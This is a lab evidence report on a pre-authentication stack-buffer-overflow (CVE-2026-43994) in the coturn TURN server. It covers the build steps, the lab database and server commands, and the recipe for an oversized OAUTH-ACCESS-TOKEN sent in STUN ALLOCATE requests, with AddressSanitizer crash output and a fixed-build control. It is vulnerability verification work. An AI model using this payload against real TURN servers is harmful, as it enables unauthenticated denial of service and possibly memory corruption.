# Live wire evidence — CVE-2026-43994 / GHSA-74pg-rfh2-5qw5 (2026-11-30)

Author observation on loopback only. This upgrades the earlier harness-only
R4 LIMITED result to **wire-reachable R4**: the vulnerable sink is reached by
a real pre-auth STUN/TURN request against a live coturn process. R5 is NOT
CLAIMED.

## Pinned bytes and build

- Vulnerable archive `6e8dd731` (`pins/vuln.tar.gz`), fixed `46368b3e`
  (`pins/fixed.tar.gz`); hashes in `PROVENANCE.md`. The extracted trees
  `src-vuln/` and `src-fixed/` were not modified.
- CMake expects `${CMAKE_SOURCE_DIR}/src/...`; the extracted trees do not have
  that prefix, so each build uses a copy plus a symlink:
  `cp -a src-vuln coturn-src-vuln && ln -s . coturn-src-vuln/src`
  (same for `src-fixed` -> `coturn-src-fixed`).
- Four local cmake shims under `coturn-cmake/` supply the missing
  `FindLibevent`, `FindSQLite`, the `CheckFunctionExists` /
  `CMakePackageConfigHelpers` / `GNUInstallDirs` prelude and a disabled mongo
  config. They change no pinned source byte.
- Full server build (vuln shown; fixed swaps `src-vuln`/`build-vuln` for
  `src-fixed`/`build-fixed` and `-DVERSION=4.10.0-lab`):

```
cmake -S coturn-src-vuln -B coturn-build-vuln -Wno-dev \
  -DCMAKE_MODULE_PATH="$L/coturn-cmake" \
  -DCMAKE_PROJECT_INCLUDE_BEFORE="$L/coturn-cmake/prelude.cmake" \
  -Dmongo_DIR="$L/coturn-cmake" \
  -DCMAKE_DISABLE_FIND_PACKAGE_PostgreSQL=TRUE -DWITH_MYSQL=OFF \
  -DCMAKE_DISABLE_FIND_PACKAGE_Prometheus=TRUE -DVERSION=4.9.0-lab \
  -DCMAKE_BUILD_TYPE=Debug \
  -DCMAKE_C_FLAGS='-O0 -g -fno-omit-frame-pointer -fsanitize=address -fno-sanitize-recover=all' \
  -DCMAKE_EXE_LINKER_FLAGS='-fsanitize=address'
cmake --build coturn-build-vuln -j2
```

Toolchain: cc 13.3.0, OpenSSL 3.0.13, libevent 2.1.12-stable, sqlite3 3.45.1.

## Lab server and wire request

`coturn-wire/setup-db.py` creates a SQLite DB with schema `schema.sql` and one
row in `oauth_key`: kid `lab-kid`, `as_rs_alg=A128GCM`, `ikm_key` base64 of
bytes 0..31, `timestamp=0`, `lifetime=0`, realm `lab.example`.

Server command (one example, distinct port per case):

```
ASAN_OPTIONS=detect_leaks=0 coturn-build-vuln/bin/turnserver \
  --oauth=true -a --realm=lab.example \
  --db="$PWD/coturn-wire/turn-vuln.db" -p 3478 \
  --listening-ip=127.0.0.1 --relay-ip=127.0.0.1 --no-tls --no-dtls
```

`coturn-wire/wire-poc.py` sends two STUN ALLOCATE requests over one connected
UDP socket, each with REQUESTED-TRANSPORT and FINGERPRINT:

1. bare ALLOCATE -> 401 with REALM `lab.example` and a fresh NONCE;
2. ALLOCATE with USERNAME `lab-kid`, the echoed REALM/NONCE, a 1023-byte
   OAUTH-ACCESS-TOKEN (`inputs/nonce-990.bin`: `0x03de` + 990 `0x41` bytes +
   31 zero bytes), and an arbitrary 20-byte MESSAGE-INTEGRITY. The HMAC is not
   checked before `decode_oauth_token()`.

Exact request/response hex is in the (gitignored) `coturn-wire/wire-*-poc.log`
files; the runner is `bash coturn-wire/run-wire.sh`.

## Observed cases (runner output, 2026-11-30 14:54Z)

```
CASE vuln   overflow  port=3478 poc_rc=0 asan_overflow=yes fixed_guard=no
CASE vuln   safe16    port=3479 poc_rc=0 asan_overflow=no fixed_guard=no
CASE vuln   safe256   port=3480 poc_rc=0 asan_overflow=no fixed_guard=no
CASE fixed  overflow  port=3481 poc_rc=0 asan_overflow=no fixed_guard=yes
CASE fixed  safe16    port=3482 poc_rc=0 asan_overflow=no fixed_guard=no
CASE fixed  safe256   port=3483 poc_rc=0 asan_overflow=no fixed_guard=no
```

Vulnerable overflow, `wire-vuln-overflow-server.log`:

```
==1427794==ERROR: AddressSanitizer: stack-buffer-overflow
WRITE of size 990 ... thread T18
  #0 memcpy
  #1 decode_oauth_token_gcm client/ns_turn_msg.c:2363
  #2 decode_oauth_token       client/ns_turn_msg.c:2485
  #3 get_user_key             apps/relay/userdb.c:487
  #4 auth_server_receive_message apps/relay/netengine.c:475
  #8 run_events netengine.c:1577
  #9 run_auth_server_thread netengine.c:1786
Address ... is located in stack of thread T18 at offset 568 in frame
  #0 get_user_key apps/relay/userdb.c:407
```

The client saw no second response (server aborted in the sink). Fixed overflow:
`decode_oauth_token_gcm: nonce length too large: 990 > 256` and `FINAL_CODE
401`, no ASan report. Safe 16/256 tokens: `FINAL_CODE 401`, no ASan report on
either build.

## Limits and preserved negatives

- ASan build, not a production canary build; compiler canaries and ASLR are
  unmeasured. No chosen return address, branch target, marker or command was
  observed. R5 remains NOT CLAIMED.
- The fixed binary's compiled `TURN_SOFTWARE` string still reads 4.9.0 because
  the pinned fixed commit predates the version bump; the guard at fixed
  `client/ns_turn_msg.c:2353-2356` is the positive control.
- `ASAN_OPTIONS=detect_leaks=0` is used because the unrelated OpenSSL error-path
  leak affects both builds; that leak stays a preserved negative.
- Three author-side false starts are kept in `coturn-wire/*.log`: 16-byte then
  13-byte transaction IDs and a missing FINGERPRINT all caused silent drops;
  the corrected PoC matches coturn's own client bytes captured with
  `strace -xx`.
- This is an author observation, not independent acceptance. Witness replay is
  required before any ESTABLISHED label.

## Reproducer hashes (SHA-256)

```
a5665969aabc16ccec6f15351ad66b785591e174c85bb6fb3abdc73beead0925  coturn-wire/run-wire.sh
6fe846e84860a89653455318c32d9beed072b9866d763bb17c0f1685fdc16332  coturn-wire/setup-db.py
220173218228be266ff086dcf710a80acc4b391d6990f7f7b1cb61a97924a55e  coturn-wire/wire-poc.py
5ab886dd7d667d0d149b2db3d69035d76de236b70b685ab3c4467dc3a49b925e  coturn-cmake/FindLibevent.cmake
b88f100858c25ee73b7db71f7fb90f683d59562d6205a29abe8897094eab1629  coturn-cmake/FindSQLite.cmake
af91a1d2005214bede8b48f45e7774714439f7794a68f28ddce7ce4a13733825  coturn-cmake/prelude.cmake
489a4c663a66b9d6ab0ce060fcd8881ae65bd493444ee1fe751ccbe9774bd7c8  coturn-cmake/mongoConfig.cmake
```
